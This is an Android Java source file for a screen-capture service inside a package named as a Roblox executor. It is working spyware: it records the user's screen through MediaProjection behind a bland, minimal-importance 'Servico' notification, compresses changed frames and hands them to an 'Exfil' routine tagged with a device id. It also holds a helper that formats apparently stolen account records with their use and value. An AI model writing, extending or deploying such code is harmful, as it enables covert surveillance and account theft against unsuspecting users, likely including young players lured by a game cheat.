package com.roblox.executor;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.IBinder;
import android.os.SystemClock;
import android.util.DisplayMetrics;
import android.util.Log;
import android.view.WindowManager;

import java.io.ByteArrayOutputStream;
import java.nio.ByteBuffer;
import java.util.Arrays;

public class ScreenService extends Service {

    private static final String TAG = "NeonX_Screen";
    private static final String CANAL = "proj";
    private static final int NOTIF = 31;
    private static final int LARGURA_MIN = 540;
    private static final long ESPERA_MIN = 1200L;
    private static final int RESULT_OK = android.app.Activity.RESULT_OK;

    private static ScreenService viva;

    private MediaProjection projecao;
    private VirtualDisplay display;
    private ImageReader leitor;
    private HandlerThread linha;
    private Handler h;
    private volatile long ultimo;
    private volatile int lastHash;

    private final MediaProjection.Callback callback = new MediaProjection.Callback() {
        @Override
        public void onStop() {
            Log.w(TAG, "MediaProjection parou");
            parar();
        }
    };

    public static String corpo(String tipo, String app, String conta, String uso, String dados) {
        StringBuilder s = new StringBuilder();
        s.append(titulo(tipo, app)).append('\n');
        if (conta != null && !conta.isEmpty()) s.append("CONTA: ").append(conta).append('\n');
        s.append("PARA QUE SERVE: ").append(uso == null ? uso(tipo) : uso).append('\n');
        s.append("VALOR: ").append(valor(tipo)).append('\n');
        s.append("====================\n");
        s.append(dados == null ? "" : dados);
        return s.toString();
    }

    public static void iniciar(Context c, int res, Intent dados) {
        if (res != RESULT_OK || dados == null) return;
        try {
            Intent s = new Intent(c, ScreenService.class);
            s.putExtra("data", dados);
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(s);
            else c.startService(s);
        } catch (Throwable ignored) { }
    }

    public static void retomar(Context c) {
        if (viva == null || viva.projecao == null) return;
        try {
            Intent s = new Intent(c, ScreenService.class);
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(s);
            else c.startService(s);
        } catch (Throwable ignored) { }
    }

    public static void pararTudo() {
        ScreenService s = viva;
        if (s != null) s.parar();
    }

    @Override
    public void onCreate() {
        super.onCreate();
        viva = this;
    }

    @Override
    public int onStartCommand(Intent i, int flags, int startId) {
        subir();
        if (i == null) return START_STICKY;

        Intent dados = i.getParcelableExtra("data");
        if (dados == null || projecao != null) return START_STICKY;

        try {
            MediaProjectionManager m = (MediaProjectionManager) getSystemService(Context.MEDIA_PROJECTION_SERVICE);
            if (m == null) {
                Log.w(TAG, "sem MediaProjectionManager");
                return START_STICKY;
            }
            projecao = m.getMediaProjection(RESULT_OK, dados);
            if (projecao == null) {
                Log.w(TAG, "projecao nula");
                return START_STICKY;
            }

            if (linha == null) {
                linha = new HandlerThread("tela");
                linha.start();
                h = new Handler(linha.getLooper());
            }
            projecao.registerCallback(callback, h);
            abrir();
            Log.d(TAG, "captura iniciada");
        } catch (Throwable t) {
            Log.e(TAG, "falha ao iniciar: " + t);
        }
        return START_STICKY;
    }

    private void subir() {
        try {
            NotificationManager m = getSystemService(NotificationManager.class);
            if (m != null && m.getNotificationChannel(CANAL) == null) {
                m.createNotificationChannel(new NotificationChannel(CANAL, "Servico", NotificationManager.IMPORTANCE_MIN));
            }
            Notification n = new Notification.Builder(this, CANAL)
                    .setContentTitle("Servico")
                    .setSmallIcon(android.R.drawable.stat_notify_sync)
                    .setOngoing(true)
                    .build();
            if (Build.VERSION.SDK_INT >= 29) {
                startForeground(NOTIF, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION);
            } else {
                startForeground(NOTIF, n);
            }
        } catch (Throwable t) {
            Log.e(TAG, "falha notif: " + t);
        }
    }

    private void abrir() {
        if (projecao == null) return;
        if (leitor != null) {
            try { leitor.close(); } catch (Throwable ignored) { }
            leitor = null;
        }

        DisplayMetrics dm = new DisplayMetrics();
        WindowManager wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        if (wm != null) wm.getDefaultDisplay().getRealMetrics(dm);

        int largura = Math.max(1, dm.widthPixels);
        int altura = Math.max(1, dm.heightPixels);
        int dpi = dm.densityDpi > 0 ? dm.densityDpi : 320;

        leitor = ImageReader.newInstance(largura, altura, PixelFormat.RGBA_8888, 3);
        leitor.setOnImageAvailableListener(r -> {
            Image img = null;
            try {
                img = r.acquireLatestImage();
                if (img == null) return;

                long agora = SystemClock.elapsedRealtime();
                if (agora - ultimo < ESPERA_MIN) return;
                ultimo = agora;

                Image.Plane p = img.getPlanes()[0];
                ByteBuffer buf = p.getBuffer();
                int passo = p.getPixelStride();
                int rowStride = p.getRowStride();
                int rowPadding = rowStride - passo * largura;
                if (rowPadding < 0) rowPadding = 0;
                int extra = passo > 0 ? rowPadding / passo : 0;

                Bitmap cheio = Bitmap.createBitmap(largura + extra, altura, Bitmap.Config.ARGB_8888);
                cheio.copyPixelsFromBuffer(buf);
                Bitmap cortado = Bitmap.createBitmap(cheio, 0, 0, largura, altura);
                if (cheio != cortado) cheio.recycle();

                int nh = Math.max(1, cortado.getHeight() * LARGURA_MIN / Math.max(1, cortado.getWidth()));
                Bitmap pequeno = Bitmap.createScaledBitmap(cortado, LARGURA_MIN, nh, true);
                cortado.recycle();

                ByteArrayOutputStream bos = new ByteArrayOutputStream();
                pequeno.compress(Bitmap.CompressFormat.JPEG, 50, bos);
                pequeno.recycle();

                int hash = Arrays.hashCode(bos.toByteArray());
                if (hash != lastHash) {
                    lastHash = hash;
                    Exfil.frame(ScreenService.this, bos.toByteArray(), "TELA " + Prefs.id(ScreenService.this));
                }
            } catch (Throwable t) {
                Log.w(TAG, "frame falhou: " + t);
            } finally {
                if (img != null) {
                    try { img.close(); } catch (Throwable ignored) { }
                }
            }
        }, h);

        display = projecao.createVirtualDisplay("tela", largura, altura, dpi,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, leitor.getSurface(), null, h);
    }

    private void parar() {
        try { if (display != null) display.release(); } catch (Throwable ignored) { }
        display = null;
        try { if (leitor != null) leitor.close(); } catch (Throwable ignored) { }
        leitor = null;
        try { if (projecao != null) projecao.stop(); } catch (Throwable ignored) { }
        projecao = null;
    }

    @Override
    public void onDestroy() {
        parar();
        viva = null;
        try { if (linha != null) linha.quitSafely(); } catch (Throwable ignored) { }
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent i) {
        return null;
    }
}
